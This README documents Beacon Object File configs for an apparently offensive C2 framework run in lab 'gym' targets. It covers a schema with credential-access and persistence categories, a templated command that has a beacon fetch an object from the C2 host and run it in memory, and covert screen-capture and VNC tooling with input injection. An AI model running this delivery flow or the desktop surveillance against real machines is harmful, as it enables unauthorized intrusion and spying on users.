# bofs/ — Beacon Object File configurations

One YAML file per BOF. Every file is a delivery contract between a BOF and
the lazyaddon beacon client that delivers it (`beacon` for Windows COFF
BOFs, `blacksandbeacon` for Linux ELF BOFs + the in-memory RunELF runtime).

## Schema

| field            | meaning                                                        |
|------------------|----------------------------------------------------------------|
| name             | unique BOF id; matches the filename stem                       |
| description      | one-line capability summary                                    |
| author           | source author                                                  |
| url              | upstream repository                                            |
| source_file      | upstream source path inside `url`                              |
| client           | lazyaddon client that delivers the BOF (`beacon`/`blacksandbeacon`) |
| platform         | `windows` or `linux`                                           |
| category         | `reconnaissance`, `enumeration`, `credential_access`, `persistence`, `execution`, `collection`, `privilege_escalation` |
| client_artifact  | compiled object path relative to the client addon `tool.install_path` |
| required_args    | BOF arguments the beacon command must include                  |
| optional_args    | extra accepted arguments                                       |
| mitre_technique  | MITRE ATT&CK id                                                |
| enabled          | served by the catalog only when true                           |

## Delivery flow

1. `bof_stage <name>` — locate `client_artifact` under the client addon
   install path (`external/.exploit/<client>`) and copy it to
   `sessions/temp_uploads/bofs/<name>`.
2. `bof_run <name> <beacon_client_id> [args...]` — queue
   `bof:https://<lhost>:<c2_port>/download/bofs/<name> <args>` on the C2;
   the live beacon downloads the object over the malleable channel and
   executes it in-process.
3. Results land in `sessions/<beacon_id>.records.jsonl` (beacon history)
   and `sessions/<ip>/c2/<hash>/beacon.txt`.

## Related commands

`bof_search`, `bof_info`, `bof_catalog`, `bof_list`, `bof_stage`,
`bof_run`, `bof_install`, `bof_uninstall`, `beacon_deploy`,
`bof_results`, `bof_desktop`. All are orchestratable by `auto_loop` and
`apt_chain` (see `chains/gym_metasploitable_ms2_beacon_bofs.yaml` for the
gym run).

## Desktop pair (`desktop_vnc` / `desktop_vnc_linux`)

Both BOFs ship one source each and share the same three modes, so the
operator watches the desktop of the machine where the beacon runs
(MITRE T1113 screen capture + T1021.005 VNC), read-only by default:

| mode                  | Windows beacon (COFF)                | BlackSandBeacon (ELF)                     |
|-----------------------|--------------------------------------|-------------------------------------------|
| `snap [scale]`        | GDI `BitBlt` + `GetDIBits`           | X11 `XGetImage` (libX11 via `dlopen`)      |
| `serve [port] [view\|full]` | RFB 3.8 server thread (named-event stop) | detached RFB 3.8 server fork (pid-file stop) |
| `stop`                | named event `Local\\LzDesktopVncStop` | SIGTERM to the `/tmp/.lzdskvnc.pid` pid    |

- `snap` downscales (default 50%), converts to 8-bit grayscale, RLE
  compresses and base64-streams one `LZDESKTOP1` block back over the
  beacon channel. The CLI decodes it into
  `sessions/screenshots/<client>_<ts>_<w>x<h>.bmp`.
- `serve` binds the RFB listener on the beacon host (default 5900); any
  VNC client (`vncviewer <rhost>:<port>`) watches the live desktop at
  half resolution. `view` (default) never touches input; `full` adds
  mouse/keyboard injection (documented lab capability).
- Windows beacon plumbing: the `bof:` command now base64-decodes the
  object (C2 `/bof/` wire format) and captures BOF output into the
  encrypted tasking response (1 MiB response buffer).
- Build: `external/.exploit/beacon/bof/desktop_vnc/build.sh` (mingw COFF)
  and `make bof-desktop_vnc` inside the blacksandbeacon checkout (ELF).

Chains: `gym_metasploitable_ms2_desktop_vnc` (Linux, extends the beacon
BOF sweep) and `gym_winbox_desktop_vnc` (Windows, extends the
CompressLoader beacon delivery). Both start with `scope add <target-ip>`
so the whole desktop campaign stays inside the authorized scope.
